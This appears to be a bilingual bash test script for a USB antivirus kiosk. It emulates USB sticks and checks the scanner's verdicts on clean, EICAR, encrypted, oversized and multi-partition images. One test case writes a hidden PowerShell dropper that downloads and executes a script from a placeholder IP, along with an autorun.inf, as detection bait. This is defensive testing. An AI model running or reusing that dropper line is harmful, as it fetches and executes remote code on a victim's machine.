#!/usr/bin/env bash
# usb-gadget-test.sh : tests de bout en bout de la Station Blanche, sans clé
# physique. Chaque cas fabrique une image disque, la « branche » comme un vrai
# périphérique de stockage USB (dummy_hcd + g_mass_storage), attend le verdict
# publié dans /run/station-blanche/status, puis « débranche » le périphérique.
# Toute la chaîne est donc testée : udev -> systemd -> scanner -> verdict.
# EN: End-to-end tests without a physical stick. Each case builds a disk
#     image, plugs it in as a real USB mass-storage device (dummy_hcd +
#     g_mass_storage), waits for the verdict in /run/station-blanche/status,
#     then unplugs it. The whole chain is exercised: udev -> systemd ->
#     scanner -> verdict.
#
# Usage (root, sur une station installée / on an installed station) :
#   bash tests/usb-gadget-test.sh            # tous les cas / all cases
#   bash tests/usb-gadget-test.sh eicar      # un cas / one case
set -uo pipefail

WORK=/var/tmp/sb-tests
STATUS=/run/station-blanche/status
TIMEOUT=600
EICAR='X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
PASS=0; FAIL=0; RESULTS=()

[[ $EUID -eq 0 ]] || { echo "À lancer en root / run as root"; exit 1; }
command -v zip >/dev/null || DEBIAN_FRONTEND=noninteractive apt-get install -y -qq zip >/dev/null
command -v sfdisk >/dev/null || DEBIAN_FRONTEND=noninteractive apt-get install -y -qq fdisk >/dev/null
mkdir -p "$WORK"

field() { grep -E "^$1=" "$STATUS" 2>/dev/null | head -1 | cut -d= -f2-; }

# new_image <nom> <taille Mo> : image vierge / blank image
new_image() { rm -f "$WORK/$1.img"; truncate -s "${2}M" "$WORK/$1.img"; echo "$WORK/$1.img"; }

# with_fs <image> <mkfs…> : formate le disque entier et le monte dans $WORK/mnt
# EN: formats the whole image and mounts it on $WORK/mnt
with_fs() {
    local img=$1; shift
    "$@" "$img" >/dev/null 2>&1
    mkdir -p "$WORK/mnt"; mount -o loop "$img" "$WORK/mnt"
}
done_fs() { sync; umount "$WORK/mnt"; }

# plug <image> <verdict attendu> <description> [motif attendu dans le log]
# EN: plug <image> <expected verdict> <description> [pattern expected in log]
plug() {
    local img=$1 expected=$2 desc=$3 pattern=${4:-} state="" t=0 log
    modprobe dummy_hcd 2>/dev/null
    modprobe g_mass_storage file="$img" ro=1 removable=1 stall=0 || { echo "g_mass_storage KO"; return 1; }
    # Attente du verdict / Wait for the verdict
    while (( t < TIMEOUT )); do
        state=$(field state)
        case "$state" in infected|clean|partial|error) break ;; esac
        sleep 2; t=$((t + 2))
    done
    log=$(field log)
    local ok=1
    [[ "$state" == "$expected" ]] || ok=0
    if [[ -n "$pattern" ]] && ! grep -qE "$pattern" "$log" "$log".* 2>/dev/null; then ok=0; fi
    if (( ok )); then PASS=$((PASS + 1)); RESULTS+=("OK    $desc -> $state (${t}s)")
    else FAIL=$((FAIL + 1)); RESULTS+=("ÉCHEC $desc -> obtenu '$state', attendu '$expected'${pattern:+ + /$pattern/} (log : $log)"); fi
    echo "${RESULTS[-1]}"
    # Débranchement puis retour à l'attente / Unplug, then back to idle
    rmmod g_mass_storage
    t=0; while [[ "$(field state)" != idle ]] && (( t < 60 )); do sleep 1; t=$((t + 1)); done
}

case_clean() {
    local img; img=$(new_image clean 64)
    with_fs "$img" mkfs.vfat -n PROPRE
    echo "Compte rendu de réunion" > "$WORK/mnt/notes.txt"; mkdir "$WORK/mnt/photos"
    head -c 200000 /dev/urandom > "$WORK/mnt/photos/img001.jpg"
    done_fs
    plug "$img" clean "Clé saine (FAT)"
}

case_rootonly() {
    # ext4 : lost+found et un fichier réservés à root doivent être analysés
    # EN: ext4: lost+found and a root-only file must be scanned
    local img; img=$(new_image rootonly 64)
    with_fs "$img" mkfs.ext4 -q -F -L PRIVE
    echo "bulletin de paie" > "$WORK/mnt/prive.txt"; chmod 600 "$WORK/mnt/prive.txt"
    done_fs
    plug "$img" clean "ext4 avec fichiers réservés à root -> analysés"
}

case_eicar() {
    local img; img=$(new_image eicar 64)
    with_fs "$img" mkfs.exfat -L EICAR
    printf '%s' "$EICAR" > "$WORK/mnt/eicar.com"
    done_fs
    plug "$img" infected "EICAR (exFAT, ClamAV)" 'Eicar'
}

case_yara() {
    # Motifs que seul YARA détecte (règles baseline) : autorun.inf et dropper PowerShell
    # EN: Patterns only YARA flags (baseline rules): autorun.inf and PowerShell dropper
    local img; img=$(new_image yara 64)
    with_fs "$img" mkfs.vfat -n YARA
    printf '[autorun]\r\nopen=setup.exe\r\nicon=setup.exe,0\r\n' > "$WORK/mnt/autorun.inf"
    printf '%s\n' "powershell -WindowStyle Hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')\"" > "$WORK/mnt/maj.cmd"
    done_fs
    plug "$img" infected "Détection YARA seule (autorun.inf, dropper PowerShell)" 'Autorun_Inf_With_Open'
}

case_encrypted() {
    local img; img=$(new_image chiffre 64)
    with_fs "$img" mkfs.vfat -n CHIFFRE
    echo "données confidentielles" > "$WORK/secret.txt"
    (cd "$WORK" && zip -q -P motdepasse "$WORK/mnt/archive.zip" secret.txt)
    done_fs
    plug "$img" partial "Archive ZIP chiffrée -> analyse incomplète" 'Heuristics\.Encrypted'
}

case_oversize() {
    # Fichier au-delà de MaxFileSize (100 Mo par défaut dans clamd)
    # EN: File beyond MaxFileSize (100 MB by default in clamd)
    local img; img=$(new_image gros 300)
    with_fs "$img" mkfs.ext4 -q -F -L GROS
    head -c 150M /dev/urandom > "$WORK/mnt/sauvegarde.bin"
    done_fs
    plug "$img" partial "Fichier > MaxFileSize -> analyse incomplète" 'Heuristics\.Limits\.Exceeded'
}

case_multipart() {
    # Partition 1 saine (FAT), partition 2 infectée (ext4) : un seul verdict « infected »
    # EN: Partition 1 clean (FAT), partition 2 infected (ext4): one "infected" verdict
    local img loop; img=$(new_image multi 200)
    printf 'label: dos\n,90M,c\n,,83\n' | sfdisk -q "$img"
    loop=$(losetup -f --show -P "$img")
    mkfs.vfat -n P1 "${loop}p1" >/dev/null; mkfs.ext4 -q -F -L P2 "${loop}p2"
    mkdir -p "$WORK/mnt"
    mount "${loop}p1" "$WORK/mnt"; echo "saine" > "$WORK/mnt/lisezmoi.txt"; umount "$WORK/mnt"
    mount "${loop}p2" "$WORK/mnt"; printf '%s' "$EICAR" > "$WORK/mnt/cache.com"; umount "$WORK/mnt"
    losetup -d "$loop"
    plug "$img" infected "Deux partitions (saine + infectée), verdict unique" 'Partition 2/2'
}

case_nofs() {
    local img; img=$(new_image vierge 32)
    plug "$img" error "Support sans système de fichiers -> erreur explicite"
}

CASES=(clean rootonly eicar yara encrypted oversize multipart nofs)
[[ $# -gt 0 ]] && CASES=("$@")
for c in "${CASES[@]}"; do "case_$c"; done

echo
echo "===== Résumé : $PASS OK, $FAIL échec(s) ====="
printf '%s\n' "${RESULTS[@]}"
rm -rf "$WORK"
(( FAIL == 0 ))
